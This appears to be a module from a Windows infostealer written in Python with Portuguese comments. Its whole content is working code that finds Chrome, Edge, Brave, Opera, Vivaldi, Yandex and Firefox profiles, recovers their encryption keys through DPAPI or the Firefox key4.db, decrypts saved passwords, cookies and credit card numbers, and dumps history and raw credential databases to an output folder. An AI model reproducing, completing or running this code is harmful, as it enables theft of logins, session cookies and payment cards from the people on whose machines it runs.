"""Chromium (DPAPI + AES-GCM) e Firefox (NSS/PBKDF2)."""

import base64
import json
import os

from .config import CONFIG
from .crypto import aes_cbc_decrypt, aes_gcm_decrypt, dpapi_decrypt, unpad
from .util import copy_locked, dump_sqlite, log

LOCAL = os.environ.get("LOCALAPPDATA", "")
ROAMING = os.environ.get("APPDATA", "")

CHROMIUM = {
    "Chrome": os.path.join(LOCAL, r"Google\Chrome\User Data"),
    "Edge": os.path.join(LOCAL, r"Microsoft\Edge\User Data"),
    "Brave": os.path.join(LOCAL, r"BraveSoftware\Brave-Browser\User Data"),
    "Opera": os.path.join(ROAMING, r"Opera Software\Opera Stable"),
    "Opera GX": os.path.join(ROAMING, r"Opera Software\Opera GX Stable"),
    "Vivaldi": os.path.join(LOCAL, r"Vivaldi\User Data"),
    "Yandex": os.path.join(LOCAL, r"Yandex\YandexBrowser\User Data"),
}

FIREFOX = os.path.join(ROAMING, "Mozilla", "Firefox", "Profiles")


def _master_key(user_data: str) -> bytes:
    state = os.path.join(user_data, "Local State")
    with open(state, "r", encoding="utf-8") as f:
        raw = json.load(f)["os_crypt"]["encrypted_key"]
    blob = base64.b64decode(raw)
    return dpapi_decrypt(blob[5:] if blob.startswith(b"DPAPI") else blob)


def _decrypt(blob: bytes, key: bytes) -> str:
    if not blob:
        return ""
    if blob[:3] in (b"v10", b"v11"):
        return aes_gcm_decrypt(key, blob[3:15], blob[15:]).decode("utf-8", "replace")
    if blob[:3] == b"v20":
        raise ValueError("app-bound (Chrome 127+)")
    return dpapi_decrypt(blob).decode("utf-8", "replace")


def _profiles(user_data: str):
    if os.path.isfile(os.path.join(user_data, "Local State")):
        yield user_data
        return
    if not os.path.isdir(user_data):
        return
    for name in os.listdir(user_data):
        p = os.path.join(user_data, name)
        if name in ("Default", "Guest Profile") or name.startswith("Profile "):
            if os.path.isfile(os.path.join(p, "Preferences")):
                yield p


def _chromium(browser: str, user_data: str, out: str) -> None:
    key = None
    for prof in _profiles(user_data):
        try:
            key = key or _master_key(user_data)
        except Exception:
            key = None
        tag = os.path.basename(prof) or "Default"

        # senhas
        db = os.path.join(prof, "Login Data")
        if os.path.isfile(db):
            rows = dump_sqlite(db, "SELECT origin_url, username_value, password_value FROM logins")
            lines = []
            for url, user, pwd in rows:
                try:
                    pw = _decrypt(pwd, key) if key else "<sem chave>"
                except Exception:
                    pw = "<v20/erro>"
                if user or pw:
                    lines.append(f"{url}\n  user: {user}\n  pass: {pw}\n")
            _write(out, f"{browser}/passwords_{tag}.txt", lines)

        # cookies
        for cname in (os.path.join(prof, "Network", "Cookies"), os.path.join(prof, "Cookies")):
            if os.path.isfile(cname):
                rows = dump_sqlite(
                    cname,
                    "SELECT host_key, name, encrypted_value, expires_utc FROM cookies",
                )
                lines = []
                for host, name, val, exp in rows:
                    try:
                        v = _decrypt(val, key) if key else ""
                    except Exception:
                        v = ""
                    if v:
                        lines.append(f"{host}\t{name}\t{v}\t{exp}")
                _write(out, f"{browser}/cookies_{tag}.txt", lines)
                copy_locked(cname, os.path.join(out, f"{browser}/raw/{tag}_Cookies"))
                break

        # cartões / autofill
        wd = os.path.join(prof, "Web Data")
        if os.path.isfile(wd):
            rows = dump_sqlite(
                wd,
                "SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year FROM credit_cards",
            )
            lines = []
            for nome, num, mes, ano in rows:
                try:
                    n = _decrypt(num, key) if key else "<v20>"
                except Exception:
                    n = "<v20>"
                lines.append(f"{nome} | {n} | {mes:02d}/{ano}")
            _write(out, f"{browser}/cards_{tag}.txt", lines)

        # histórico (resumo)
        hist = os.path.join(prof, "History")
        if os.path.isfile(hist):
            rows = dump_sqlite(
                hist, "SELECT url, title FROM urls ORDER BY last_visit_time DESC LIMIT 300"
            )
            _write(out, f"{browser}/history_{tag}.txt", [f"{u}\t{t}" for u, t in rows])


def _ff_key(key4: str) -> bytes:
    import hashlib

    rows = dump_sqlite(key4, "SELECT item1, item2 FROM metaData WHERE id='password'")
    if not rows:
        raise ValueError("key4.db sem metadados")
    salt, item2 = rows[0]
    hp = hashlib.sha1(salt).digest()
    key = hashlib.pbkdf2_hmac("sha256", hp, salt, 1, 32)
    check = aes_cbc_decrypt(key, item2[4:20], item2[20:])
    if b"password-check" not in check:
        raise ValueError("master password ativa")
    a11 = dump_sqlite(key4, "SELECT a11 FROM nssPrivate")[0][0]
    i = a11.find(b"\x04\x10")
    return aes_cbc_decrypt(key, a11[i + 2:i + 18], a11[i + 18:])


def _ff_field(blob_b64: str, key: bytes) -> str:
    raw = base64.b64decode(blob_b64)
    i = raw.find(b"\x04\x10")
    iv, ct = raw[i + 2:i + 18], raw[i + 18:]
    if ct[:2] == b"\x04\x10":
        ct = ct[2:]
    return unpad(aes_cbc_decrypt(key, iv, ct)).decode("utf-8", "replace")


def _firefox(out: str) -> None:
    if not os.path.isdir(FIREFOX):
        return
    for prof in os.listdir(FIREFOX):
        p = os.path.join(FIREFOX, prof)
        logins = os.path.join(p, "logins.json")
        key4 = os.path.join(p, "key4.db")
        if not (os.path.isfile(logins) and os.path.isfile(key4)):
            continue
        lines = []
        try:
            key = _ff_key(key4)
            with open(logins, "r", encoding="utf-8") as f:
                data = json.load(f)
            for item in data.get("logins", []):
                try:
                    u = _ff_field(item["encryptedUsername"], key)
                    pw = _ff_field(item["encryptedPassword"], key)
                except Exception:
                    u, pw = "<erro>", "<erro>"
                lines.append(f"{item.get('hostname')}\n  user: {u}\n  pass: {pw}\n")
        except Exception as e:
            lines.append(f"# falha: {e}")
        _write(out, f"Firefox/passwords_{prof}.txt", lines)
        for f in ("logins.json", "key4.db", "cookies.sqlite", "cert9.db"):
            src = os.path.join(p, f)
            if os.path.isfile(src):
                copy_locked(src, os.path.join(out, f"Firefox/raw/{prof}_{f}"))


def _write(out: str, rel: str, lines) -> None:
    if not lines:
        return
    path = os.path.join(out, rel)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8", errors="replace") as f:
        f.write("\n".join(lines))


def grab(out: str) -> None:
    for browser in CONFIG["target_browsers"]:
        if browser == "Firefox":
            _firefox(out)
            continue
        path = CHROMIUM.get(browser)
        if path and os.path.isdir(path):
            try:
                _chromium(browser, path, out)
            except Exception as e:
                log(f"! {browser}: {e}")